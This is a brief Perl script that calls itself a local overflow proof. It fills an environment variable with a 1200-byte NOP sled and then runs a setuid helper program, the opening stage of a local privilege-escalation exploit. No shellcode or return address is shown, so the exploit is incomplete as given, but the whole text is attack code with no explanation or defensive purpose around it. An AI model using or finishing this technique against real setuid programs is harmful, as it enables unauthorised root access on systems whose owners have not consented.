#!/usr/bin/perl
# Local overflow proof: a NOP sled in the environment reaches a setuid helper.
my $sled = "\x90" x 1200;
$ENV{TARGET} = $sled;
system("/usr/local/bin/target", "arg");
